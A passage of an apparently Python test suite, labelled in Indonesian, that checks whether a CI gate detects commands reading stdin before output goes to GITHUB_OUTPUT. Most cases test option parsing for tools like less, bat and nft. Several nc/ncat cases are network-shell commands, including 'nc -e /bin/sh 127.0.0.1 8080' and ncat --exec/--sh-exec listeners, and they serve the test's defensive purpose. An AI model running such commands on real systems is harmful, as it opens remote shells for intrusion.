                        'patch -Z f.txt p.diff: -Z bendera, berkas patch diberi: gerbang lolos (Audit 3243)', True)

    skenario_substitusi(tmp, 'sub3243j',
                        '> >(patch -lp 1 f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch -lp 1 f.txt: bundel -p di ujung menelan 1: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243k',
                        '> >(patch -lp; cat >> "$GITHUB_OUTPUT")',
                        'patch -lp menggantung: galat tanpa jalan: gerbang lolos (Audit 3243)', True)

    skenario_substitusi(tmp, 'sub3243l',
                        '> >(patch -g1 f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch -g1 f.txt: kontrol bentuk merekat tetap menguras: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3243m',
                        '> >(patch f.txt; cat >> "$GITHUB_OUTPUT")',
                        'patch f.txt: kontrol tanpa opsi tetap menguras: gerbang gagal (Audit 3243)', False)

    skenario_substitusi(tmp, 'sub3244',
                        '> >(less -h; cat >> "$GITHUB_OUTPUT")',
                        'less -h telanjang: galat Value is required: gerbang lolos (Audit 3244)', True)

    skenario_substitusi(tmp, 'sub3244b',
                        '> >(less -h 100; cat >> "$GITHUB_OUTPUT")',
                        'less -h 100: nilai max-back-scroll, tanpa berkas: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244c',
                        '> >(less -j 10; cat >> "$GITHUB_OUTPUT")',
                        'less -j 10: nilai jump-target, tanpa berkas: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244d',
                        '> >(less -k k.txt; cat >> "$GITHUB_OUTPUT")',
                        'less -k k.txt: nilai lesskey-file, tanpa berkas: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244e',
                        '> >(less -T tags.txt; cat >> "$GITHUB_OUTPUT")',
                        'less -T tags.txt: nilai tag-file, tanpa berkas: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244f',
                        '> >(less --lesskey-file k.txt; cat >> "$GITHUB_OUTPUT")',
                        'less --lesskey-file k.txt: bentuk panjang sama: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244g',
                        '> >(less --tag-file tags.txt; cat >> "$GITHUB_OUTPUT")',
                        'less --tag-file tags.txt: bentuk panjang sama: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244h',
                        '> >(less --max-back-scroll 100; cat >> "$GITHUB_OUTPUT")',
                        'less --max-back-scroll 100: bentuk panjang sama: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244i',
                        '> >(less -t foo; cat >> "$GITHUB_OUTPUT")',
                        'less -t foo: tanpa tty membaca stdin (koreksi Audit 3244): gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244j',
                        '> >(less -t; cat >> "$GITHUB_OUTPUT")',
                        'less -t menggantung: galat Value is required: gerbang lolos (Audit 3244)', True)

    skenario_substitusi(tmp, 'sub3244k',
                        '> >(less -j 10 lf.txt; cat >> "$GITHUB_OUTPUT")',
                        'less -j 10 lf.txt: kontrol berkas operand: gerbang lolos (Audit 3244)', True)

    skenario_substitusi(tmp, 'sub3244l',
                        '> >(less lf.txt; cat >> "$GITHUB_OUTPUT")',
                        'less lf.txt: kontrol berkas telanjang: gerbang lolos (Audit 3244)', True)

    skenario_substitusi(tmp, 'sub3244m',
                        '> >(less --jump-target 10; cat >> "$GITHUB_OUTPUT")',
                        'less --jump-target 10: bentuk panjang sama: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3244n',
                        '> >(less --tag foo; cat >> "$GITHUB_OUTPUT")',
                        'less --tag foo: bentuk panjang sama: gerbang gagal (Audit 3244)', False)

    skenario_substitusi(tmp, 'sub3245',
                        '> >(addr2line -fe /bin/ls; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -fe /bin/ls: -e di dalam bundel membaca stdin: gerbang gagal (Audit 3245)', False)

    skenario_substitusi(tmp, 'sub3245b',
                        '> >(addr2line -Ce /bin/ls; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -Ce /bin/ls: bundel demangle+exe sama: gerbang gagal (Audit 3245)', False)

    skenario_substitusi(tmp, 'sub3245c',
                        '> >(addr2line -afe /bin/ls; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -afe /bin/ls: bundel tiga huruf sama: gerbang gagal (Audit 3245)', False)

    skenario_substitusi(tmp, 'sub3245d',
                        '> >(addr2line -e /bin/ls; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -e /bin/ls: kontrol token persis tetap menguras: gerbang gagal (Audit 3245)', False)

    skenario_substitusi(tmp, 'sub3245e',
                        '> >(addr2line -je /bin/ls; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -je /bin/ls: -j menelan e, tanpa exe: gerbang lolos (Audit 3245)', True)

    skenario_substitusi(tmp, 'sub3245f',
                        '> >(addr2line -be /bin/ls; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -be /bin/ls: -b menelan e, tanpa exe: gerbang lolos (Audit 3245)', True)

    skenario_substitusi(tmp, 'sub3245g',
                        '> >(addr2line -fe /bin/ls 0x1234; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -fe /bin/ls 0x1234: kontrol alamat operand: gerbang lolos (Audit 3245)', True)

    skenario_substitusi(tmp, 'sub3245h',
                        '> >(addr2line /bin/ls; cat >> "$GITHUB_OUTPUT")',
                        'addr2line /bin/ls: kontrol tanpa -e menolak jalan: gerbang lolos (Audit 3245)', True)

    skenario_substitusi(tmp, 'sub3245i',
                        '> >(addr2line -efoo; cat >> "$GITHUB_OUTPUT")',
                        'addr2line -efoo: kontrol bentuk merekat tetap menguras: gerbang gagal (Audit 3245)', False)

    skenario_substitusi(tmp, 'sub3246',
                        '> >(bat --tabs 4; cat >> "$GITHUB_OUTPUT")',
                        'bat --tabs 4: nilai lebar tab, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246b',
                        '> >(bat --decorations never; cat >> "$GITHUB_OUTPUT")',
                        'bat --decorations never: nilai dekorasi, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246c',
                        '> >(bat --paging never; cat >> "$GITHUB_OUTPUT")',
                        'bat --paging never: nilai paging, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246d',
                        '> >(bat --color never; cat >> "$GITHUB_OUTPUT")',
                        'bat --color never: nilai warna, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246e',
                        '> >(bat --pager less; cat >> "$GITHUB_OUTPUT")',
                        'bat --pager less: nilai pager, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246f',
                        '> >(bat --squeeze-limit 5; cat >> "$GITHUB_OUTPUT")',
                        'bat --squeeze-limit 5: nilai batas, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246g',
                        '> >(bat --italic-text always; cat >> "$GITHUB_OUTPUT")',
                        'bat --italic-text always: nilai italic, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246h',
                        '> >(bat --strip-ansi always; cat >> "$GITHUB_OUTPUT")',
                        'bat --strip-ansi always: nilai strip, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246i',
                        '> >(bat --binary as-text; cat >> "$GITHUB_OUTPUT")',
                        'bat --binary as-text: nilai biner, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246j',
                        '> >(bat --nonprintable-notation unicode; cat >> "$GITHUB_OUTPUT")',
                        'bat --nonprintable-notation unicode: nilai notasi, tanpa berkas: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246k',
                        '> >(bat --completion bash; cat >> "$GITHUB_OUTPUT")',
                        'bat --completion bash: cetak completion lalu keluar: gerbang lolos (Audit 3246)', True)

    skenario_substitusi(tmp, 'sub3246l',
                        '> >(bat --completion=bash; cat >> "$GITHUB_OUTPUT")',
                        'bat --completion=bash: bentuk = sama: gerbang lolos (Audit 3246)', True)

    skenario_substitusi(tmp, 'sub3246m',
                        '> >(bat --pager --completion; cat >> "$GITHUB_OUTPUT")',
                        'bat --pager --completion: --completion jadi nilai pager: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246n',
                        '> >(bat -r 1:5; cat >> "$GITHUB_OUTPUT")',
                        'bat -r 1:5: bentuk pendek line-range: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246o',
                        '> >(bat -H 1:2; cat >> "$GITHUB_OUTPUT")',
                        'bat -H 1:2: bentuk pendek highlight-line: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3246p',
                        '> >(bat file.txt; cat >> "$GITHUB_OUTPUT")',
                        'bat file.txt: kontrol berkas operand: gerbang lolos (Audit 3246)', True)

    skenario_substitusi(tmp, 'sub3246q',
                        '> >(bat --tabs 4 file.txt; cat >> "$GITHUB_OUTPUT")',
                        'bat --tabs 4 file.txt: kontrol nilai + berkas: gerbang lolos (Audit 3246)', True)

    skenario_substitusi(tmp, 'sub3246r',
                        '> >(bat -; cat >> "$GITHUB_OUTPUT")',
                        'bat -: kontrol operand - adalah stdin: gerbang gagal (Audit 3246)', False)

    skenario_substitusi(tmp, 'sub3247',
                        '> >(nc --ssl-cert cert.pem -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc --ssl-cert cert.pem -l -p 8080: opsi panjang tak dikenal 1.226, mode listen: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247b',
                        '> >(nc -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -l -p 8080: kontrol listen telanjang tetap lolos: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247c',
                        '> >(ncat --exec /bin/cat -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --exec /bin/cat -l -p 8080: nilai exec, mode listen: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247d',
                        '> >(ncat --sh-exec /bin/cat -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --sh-exec /bin/cat -l -p 8080: bentuk panjang sh-exec: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247e',
                        '> >(ncat --lua-exec x.lua -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --lua-exec x.lua -l -p 8080: nilai skrip lua: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247f',
                        '> >(ncat --idle-timeout 5 -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --idle-timeout 5 -l -p 8080: bentuk panjang idle-timeout: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247g',
                        '> >(ncat --max-conns 3 -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --max-conns 3 -l -p 8080: bentuk panjang max-conns: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247h',
                        '> >(ncat --proxy-type socks5 -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --proxy-type socks5 -l -p 8080: nilai tipe proxy: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247i',
                        '> >(ncat --allow 10.0.0.1 -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --allow 10.0.0.1 -l -p 8080: nilai allow: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247j',
                        '> >(ncat --deny 10.0.0.1 -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --deny 10.0.0.1 -l -p 8080: nilai deny: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247k',
                        '> >(ncat --ssl-key key.pem -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --ssl-key key.pem -l -p 8080: nilai kunci ssl: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247l',
                        '> >(ncat --ssl-trustfile ca.pem -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --ssl-trustfile ca.pem -l -p 8080: nilai trustfile: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247m',
                        '> >(ncat --ssl-ciphers HIGH -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --ssl-ciphers HIGH -l -p 8080: nilai cipher: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247n',
                        '> >(ncat --ssl-servername example.com -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --ssl-servername example.com -l -p 8080: nilai servername: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247o',
                        '> >(nc host 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc host 8080: kontrol mode connect tetap menguras: gerbang gagal (Audit 3247)', False)

    skenario_substitusi(tmp, 'sub3247p',
                        '> >(nc -e name -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -e name -l -p 8080: -e tak dikenal 1.226, mode listen: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247q',
                        '> >(nc -R ca.pem -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -R ca.pem -l -p 8080: -R tak dikenal 1.226, mode listen: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247r',
                        '> >(ncat --ssl-alpn h2 -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --ssl-alpn h2 -l -p 8080: nilai alpn: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247s',
                        '> >(ncat --allowfile hosts.txt -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --allowfile hosts.txt -l -p 8080: nilai berkas allow: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3247t',
                        '> >(nc -o staple.der -l -p 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -o staple.der -l -p 8080: -o tak dikenal 1.226, mode listen: gerbang lolos (Audit 3247)', True)

    skenario_substitusi(tmp, 'sub3303',
                        '> >(nc -d 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -d 127.0.0.1 8080: detach OpenBSD, stdin dilepas: gerbang lolos (Audit 3290)', True)

    skenario_substitusi(tmp, 'sub3303b',
                        '> >(nc -vd host 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -vd host 8080: bundel detach: gerbang lolos (Audit 3290)', True)

    skenario_substitusi(tmp, 'sub3303c',
                        '> >(ncat --exec cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --exec cat mode connect: stdin perintah = soket: gerbang lolos (Audit 3291)', True)

    skenario_substitusi(tmp, 'sub3303d',
                        '> >(ncat --sh-exec cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --sh-exec cat mode connect: stdin perintah = soket: gerbang lolos (Audit 3291)', True)

    skenario_substitusi(tmp, 'sub3303e',
                        '> >(ncat -e cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat -e cat mode connect: stdin perintah = soket: gerbang lolos (Audit 3291)', True)

    skenario_substitusi(tmp, 'sub3303f',
                        '> >(ncat --lua-exec foo host 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat --lua-exec foo mode connect: stdin skrip = soket: gerbang lolos (Audit 3291)', True)

    skenario_substitusi(tmp, 'sub3319',
                        '> >(nc --exec cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc --exec cat: OpenBSD nc tak punya opsi ini, galat sebelum baca stdin: gerbang lolos (Audit 3319)', True)

    skenario_substitusi(tmp, 'sub3319b',
                        '> >(nc --sh-exec cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc --sh-exec cat: opsi tak dikenal OpenBSD nc: gerbang lolos (Audit 3319)', True)

    skenario_substitusi(tmp, 'sub3319c',
                        '> >(nc --lua-exec foo host 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc --lua-exec foo: opsi tak dikenal OpenBSD nc: gerbang lolos (Audit 3319)', True)

    skenario_substitusi(tmp, 'sub3319d',
                        '> >(netcat --exec cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'netcat --exec cat: alias nc, opsi tak dikenal: gerbang lolos (Audit 3319)', True)

    skenario_substitusi(tmp, 'sub3319e',
                        '> >(nc.openbsd --exec cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc.openbsd --exec cat: opsi tak dikenal: gerbang lolos (Audit 3319)', True)

    skenario_substitusi(tmp, 'sub3319f',
                        '> >(nc --exec=cat host 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc --exec=cat: bentuk = opsi tak dikenal: gerbang lolos (Audit 3319)', True)

    # Audit 3378: model bernilai_nc dipatok ke nc OpenBSD 1.226 -
    # Audit 3378: -Z bendera DCCP (bukan bernilai), -e/-o/-g/-G/
    # Audit 3378: -H/-K/-R tak ada di 1.226; guard opsi-tak-dikenal
    # Audit 3378: baru untuk nc non-ncat. Semua skenario ini
    # Audit 3378: GAGAL (gerbang gagal) sebelum perbaikan dan
    # Audit 3378: LOLOS sesudahnya - kecuali dua kontrol di akhir.
    skenario_substitusi(tmp, 'sub3378',
                        '> >(nc -Z -z 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -Z -z: -Z bendera DCCP, -z pindai: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378b',
                        '> >(nc -Z -d 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -Z -d: -Z bendera, -d detach: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378c',
                        '> >(nc -e /bin/sh 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -e: opsi tak dikenal 1.226, mati sebelum baca stdin: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378d',
                        '> >(nc -o out 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -o: opsi tak dikenal 1.226: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378e',
                        '> >(nc -g gw 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -g: opsi tak dikenal 1.226: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378f',
                        '> >(nc -R ca.pem 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -R: opsi tak dikenal 1.226: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378g',
                        '> >(nc -H foo 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -H: opsi tak dikenal 1.226: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378h',
                        '> >(nc -K key 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -K: opsi tak dikenal 1.226: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378i',
                        '> >(nc -vo out 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -vo: -o tak dikenal di dalam bundel: gerbang lolos (Audit 3378)', True)

    skenario_substitusi(tmp, 'sub3378j',
                        '> >(ncat -o out host 8080; cat >> "$GITHUB_OUTPUT")',
                        'ncat -o out host 8080: -o tetap bernilai di ncat, mode connect menguras: gerbang gagal (Audit 3378)', False)

    skenario_substitusi(tmp, 'sub3378k',
                        '> >(nc -Z 127.0.0.1 8080; cat >> "$GITHUB_OUTPUT")',
                        'nc -Z host 8080: -Z bendera, tak menelan host: gerbang gagal (Audit 3378)', False)

    skenario_substitusi(tmp, 'sub3248',
                        '> >(nft; cat >> "$GITHUB_OUTPUT")',
                        'nft telanjang: tanpa -f/-i/perintah membaca stdin: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248b',
                        '> >(nft -i; cat >> "$GITHUB_OUTPUT")',
                        'nft -i: mode interaktif membaca stdin: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248c',
                        '> >(nft --interactive; cat >> "$GITHUB_OUTPUT")',
                        'nft --interactive: bentuk panjang interaktif: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248d',
                        '> >(nft -f -; cat >> "$GITHUB_OUTPUT")',
                        'nft -f -: nilai - adalah stdin: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248e',
                        '> >(nft -f rules.nft; cat >> "$GITHUB_OUTPUT")',
                        'nft -f rules.nft: membaca berkas: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248f',
                        '> >(nft list ruleset; cat >> "$GITHUB_OUTPUT")',
                        'nft list ruleset: perintah dijalankan, stdin tak dibaca: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248g',
                        '> >(nft -c; cat >> "$GITHUB_OUTPUT")',
                        'nft -c: mode cek tanpa berkas/perintah membaca stdin: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248h',
                        '> >(nft -c list ruleset; cat >> "$GITHUB_OUTPUT")',
                        'nft -c list ruleset: perintah dicek, stdin tak dibaca: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248i',
                        '> >(nft --file=/dev/fd/0; cat >> "$GITHUB_OUTPUT")',
                        'nft --file=/dev/fd/0: bentuk = jalur stdin: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248j',
                        '> >(nft --file=rules.nft; cat >> "$GITHUB_OUTPUT")',
                        'nft --file=rules.nft: bentuk = berkas: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248k',
                        '> >(nft -ffile.nft; cat >> "$GITHUB_OUTPUT")',
                        'nft -ffile.nft: -f merekat berkas: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248l',
                        '> >(nft -h; cat >> "$GITHUB_OUTPUT")',
                        'nft -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248m',
                        '> >(nft -v; cat >> "$GITHUB_OUTPUT")',
                        'nft -v: versi keluar tanpa baca stdin: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248n',
                        '> >(nft -D x=y -f -; cat >> "$GITHUB_OUTPUT")',
                        'nft -D x=y -f -: define bersama -f stdin: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248o',
                        '> >(nft -D x=y; cat >> "$GITHUB_OUTPUT")',
                        'nft -D x=y: define tanpa -f galat: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248p',
                        '> >(nft -I /etc/nft; cat >> "$GITHUB_OUTPUT")',
                        'nft -I /etc/nft: hanya includepath, tanpa perintah membaca stdin: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248q',
                        '> >(nft -I /etc/nft list ruleset; cat >> "$GITHUB_OUTPUT")',
                        'nft -I /etc/nft list ruleset: includepath lalu perintah: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248r',
                        '> >(nft -cf-; cat >> "$GITHUB_OUTPUT")',
                        'nft -cf-: bundel berakhiran f-: gerbang gagal (Audit 3248)', False)

    skenario_substitusi(tmp, 'sub3248s',
                        '> >(nft -Df-; cat >> "$GITHUB_OUTPUT")',
                        'nft -Df-: f adalah nilai -D, define tanpa -f galat: gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3248t',
                        '> >(nft -- -i; cat >> "$GITHUB_OUTPUT")',
                        'nft -- -i: sesudah --, -i adalah perintah (galat): gerbang lolos (Audit 3248)', True)

    skenario_substitusi(tmp, 'sub3305',
                        '> >(nft --bogus -f -; cat >> "$GITHUB_OUTPUT")',
                        'nft --bogus -f -: opsi tak dikenal, galat getopt sebelum -f: gerbang lolos (Audit 3292)', True)

    skenario_substitusi(tmp, 'sub3305b',
                        '> >(nft -V; cat >> "$GITHUB_OUTPUT")',
                        'nft -V: versi keluar selama urai getopt, sebelum -f: gerbang lolos (Audit 3292)', True)

    skenario_substitusi(tmp, 'sub3305c',
                        '> >(nft --interactive=x; cat >> "$GITHUB_OUTPUT")',
                        'nft --interactive=x: bendera bool dengan =nilai, galat getopt: gerbang lolos (Audit 3292)', True)

    skenario_substitusi(tmp, 'sub3305d',
                        '> >(nft --bogus list ruleset; cat >> "$GITHUB_OUTPUT")',
                        'nft --bogus list ruleset: opsi tak dikenal, galat getopt sebelum perintah: gerbang lolos (Audit 3292)', True)

    skenario_substitusi(tmp, 'sub3249',
                        '> >(bc -v; cat >> "$GITHUB_OUTPUT")',
                        'bc -v: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249b',
                        '> >(dc -V; cat >> "$GITHUB_OUTPUT")',
                        'dc -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249c',
                        '> >(dc -h; cat >> "$GITHUB_OUTPUT")',
                        'dc -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249d',
                        '> >(ed -V; cat >> "$GITHUB_OUTPUT")',
                        'ed -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249e',
                        '> >(hexdump -V; cat >> "$GITHUB_OUTPUT")',
                        'hexdump -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249f',
                        '> >(hexdump -h; cat >> "$GITHUB_OUTPUT")',
                        'hexdump -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249g',
                        '> >(xxd -v; cat >> "$GITHUB_OUTPUT")',
                        'xxd -v: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249h',
                        '> >(xxd -h; cat >> "$GITHUB_OUTPUT")',
                        'xxd -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249i',
                        '> >(less -V; cat >> "$GITHUB_OUTPUT")',
                        'less -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249j',
                        '> >(lzip -V; cat >> "$GITHUB_OUTPUT")',
                        'lzip -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249k',
                        '> >(lzip -h; cat >> "$GITHUB_OUTPUT")',
                        'lzip -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249l',
                        '> >(lz4 -V; cat >> "$GITHUB_OUTPUT")',
                        'lz4 -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249m',
                        '> >(lz4 -h; cat >> "$GITHUB_OUTPUT")',
                        'lz4 -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249n',
                        '> >(bat -V; cat >> "$GITHUB_OUTPUT")',
                        'bat -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249o',
                        '> >(ssh -V host; cat >> "$GITHUB_OUTPUT")',
                        'ssh -V host: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249p',
                        '> >(more -V; cat >> "$GITHUB_OUTPUT")',
                        'more -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249q',
                        '> >(more -h; cat >> "$GITHUB_OUTPUT")',
                        'more -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249r',
                        '> >(rev -V; cat >> "$GITHUB_OUTPUT")',
                        'rev -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249s',
                        '> >(pg -V; cat >> "$GITHUB_OUTPUT")',
                        'pg -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249t',
                        '> >(pg -h; cat >> "$GITHUB_OUTPUT")',
                        'pg -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249u',
                        '> >(sponge -h; cat >> "$GITHUB_OUTPUT")',
                        'sponge -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249v',
                        '> >(sponge -V; cat >> "$GITHUB_OUTPUT")',
                        'sponge -V: versi keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249w',
                        '> >(ts -h; cat >> "$GITHUB_OUTPUT")',
                        'ts -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249x',
                        '> >(vipe -h; cat >> "$GITHUB_OUTPUT")',
                        'vipe -h: bantuan keluar tanpa baca stdin: gerbang lolos (Audit 3249)', True)

    skenario_substitusi(tmp, 'sub3249y',
                        '> >(pee -h; cat >> "$GITHUB_OUTPUT")',
